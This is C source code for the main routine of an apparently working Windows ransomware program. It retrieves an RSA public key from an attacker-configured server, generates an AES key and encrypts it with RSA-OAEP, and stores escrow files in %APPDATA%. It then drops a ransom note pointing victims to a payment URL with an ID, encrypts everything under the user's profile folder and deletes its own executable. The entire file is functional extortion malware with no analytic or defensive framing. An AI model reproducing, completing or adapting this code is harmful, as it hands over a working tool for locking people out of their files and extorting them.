#include "aes.h"
#include "config.h"
#include "encrypt.h"
#include "files.h"
#include "keygen.h"
#include "delete.h"
#include "utils.h"
#include "common.h"
#include <shlobj.h>
#include <io.h>

static int write_escrow(const char *path, const char *prefix, const unsigned char *data, size_t len) {
    char temp_path[MAX_PATH] = {0};
    if (make_temp_path(path, prefix, temp_path, sizeof(temp_path)) != ERR_SUCCESS)
        return ERR_GENERAL;
    FILE *file = fopen(temp_path, "wb");
    if (!file) {
        DeleteFileA(temp_path);
        return ERR_FILE_OPEN;
    }
    size_t written = fwrite(data, 1, len, file);
    int flush_err = fflush(file);
    int commit_err = _commit(_fileno(file));
    int close_err = fclose(file);
    if (written != len || flush_err != 0 || commit_err != 0 || close_err != 0) {
        DeleteFileA(temp_path);
        return ERR_GENERAL;
    }
    if (!MoveFileExA(temp_path, path, MOVEFILE_REPLACE_EXISTING | MOVEFILE_WRITE_THROUGH)) {
        DeleteFileA(temp_path);
        return ERR_GENERAL;
    }
    return ERR_SUCCESS;
}

int main(int argc, char *argv[]) {
    (void)argc;
    char appdata_path[MAX_PATH];
    if (SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, appdata_path) != S_OK) {
        printf("Failed to get AppData path\n");
        return 1;
    }
    char key_path[MAX_PATH] = {0};
    char verify_path[MAX_PATH] = {0};
    char paths_path[MAX_PATH] = {0};
    char done_path[MAX_PATH] = {0};
    if (_snprintf_s(key_path, sizeof(key_path), _TRUNCATE, "%s\\key.enc", appdata_path) == -1 ||
        _snprintf_s(verify_path, sizeof(verify_path), _TRUNCATE, "%s\\verify.enc", appdata_path) == -1 ||
        _snprintf_s(paths_path, sizeof(paths_path), _TRUNCATE, "%s\\.paths.txt", appdata_path) == -1 ||
        _snprintf_s(done_path, sizeof(done_path), _TRUNCATE, "%s\\.paths.done", appdata_path) == -1) {
        printf("Failed to build key paths\n");
        return 1;
    }
    if (GetFileAttributesA(key_path) != INVALID_FILE_ATTRIBUTES) {
        printf("Already encrypted (key.enc exists)\n");
        return 1;
    }
    if (!DeleteFileA(paths_path) && GetLastError() != ERROR_FILE_NOT_FOUND) {
        printf("Failed to reset .paths.txt\n");
        return 1;
    }
    if (!DeleteFileA(done_path) && GetLastError() != ERROR_FILE_NOT_FOUND) {
        printf("Failed to reset .paths.done\n");
        return 1;
    }
    int id = 0;
    char pubkey[1024] = {0};
    if (get_key(&id, pubkey, sizeof(pubkey)) != ERR_SUCCESS) {
        printf("Failed to retrieve public key from server (check external_ip/keygen_port in config.ini)\n");
        return 1;
    }
    char* external_ip = get_config_value("external_ip");
    char* web_port_str = get_config_value("web_port");
    if (!external_ip || !web_port_str) {
        printf("Failed to read config\n");
        if (external_ip)
            free(external_ip);
        if (web_port_str)
            free(web_port_str);
        return 1;
    }
    char server_url[256] = {0};
    if (_snprintf_s(server_url, sizeof(server_url), _TRUNCATE, "http://%s:%s", external_ip, web_port_str) == -1) {
        free(external_ip);
        free(web_port_str);
        return 1;
    }
    free(external_ip);
    free(web_port_str);
    unsigned char aes_key[AES_KEY_SIZE] = {0};
    if (generate_random_key(aes_key, sizeof(aes_key)) != ERR_SUCCESS) {
        printf("Failed to generate AES key\n");
        return 1;
    }
    unsigned char *encrypted_key = NULL;
    size_t encrypted_len = 0;
    if (encrypt_rsa_oaep(aes_key, sizeof(aes_key), pubkey, &encrypted_key, &encrypted_len) != ERR_SUCCESS) {
        printf("Failed to encrypt AES key\n");
        zero_memory(aes_key, sizeof(aes_key));
        return 1;
    }
    const char *verify_string = "This key is valid";
    unsigned char *encrypted_verify = NULL;
    size_t encrypted_verify_len = 0;
    if (encrypt_rsa_oaep((const unsigned char *)verify_string, strlen(verify_string), pubkey, &encrypted_verify, &encrypted_verify_len) != ERR_SUCCESS) {
        printf("Failed to encrypt verification string\n");
        if (encrypted_key)
            free(encrypted_key);
        zero_memory(aes_key, sizeof(aes_key));
        return 1;
    }
    char ransom_note[1024] = {0};
    if (_snprintf_s(ransom_note, sizeof(ransom_note), _TRUNCATE,
                 "Your files have been encrypted!\n"
                 "To decrypt them, visit %s and enter the ID: %d\n"
                 "Follow the instructions there to retrieve your decryption key.\n"
                 "DO NOT DELETE the key.enc, verify.enc, .paths.txt or .paths.done files in %%APPDATA%%! If you do, you won't be able to recover your files.",
                 server_url, id) == -1) {
        if (encrypted_key)
            free(encrypted_key);
        if (encrypted_verify)
            free(encrypted_verify);
        zero_memory(aes_key, sizeof(aes_key));
        return 1;
    }
    if (create_readme(ransom_note) != ERR_SUCCESS) {
        printf("Failed to create ransom note\n");
        if (encrypted_key)
            free(encrypted_key);
        if (encrypted_verify)
            free(encrypted_verify);
        zero_memory(aes_key, sizeof(aes_key));
        return 1;
    }
    if (write_escrow(verify_path, "rsv", encrypted_verify, encrypted_verify_len) != ERR_SUCCESS) {
        printf("Failed to write verify.enc\n");
        if (encrypted_key)
            free(encrypted_key);
        if (encrypted_verify)
            free(encrypted_verify);
        zero_memory(aes_key, sizeof(aes_key));
        return 1;
    }
    if (encrypted_verify)
        free(encrypted_verify);
    if (write_escrow(key_path, "rsk", encrypted_key, encrypted_len) != ERR_SUCCESS) {
        printf("Failed to write key.enc\n");
        if (encrypted_key)
            free(encrypted_key);
        zero_memory(aes_key, sizeof(aes_key));
        return 1;
    }
    if (encrypted_key)
        free(encrypted_key);
    char users_path[MAX_PATH];
    if (SHGetFolderPathA(NULL, CSIDL_PROFILE, NULL, 0, users_path) != S_OK) {
        printf("Failed to get user profile path\n");
        zero_memory(aes_key, sizeof(aes_key));
        return 1;
    }
    if (enumerate(users_path, aes_key) != ERR_SUCCESS) {
        printf("Encryption aborted\n");
        zero_memory(aes_key, sizeof(aes_key));
        return 1;
    }
    zero_memory(aes_key, sizeof(aes_key));
    if (argv[0])
        self_delete(argv[0]);
    printf("Encryption completed.\n");
    return 0;
}
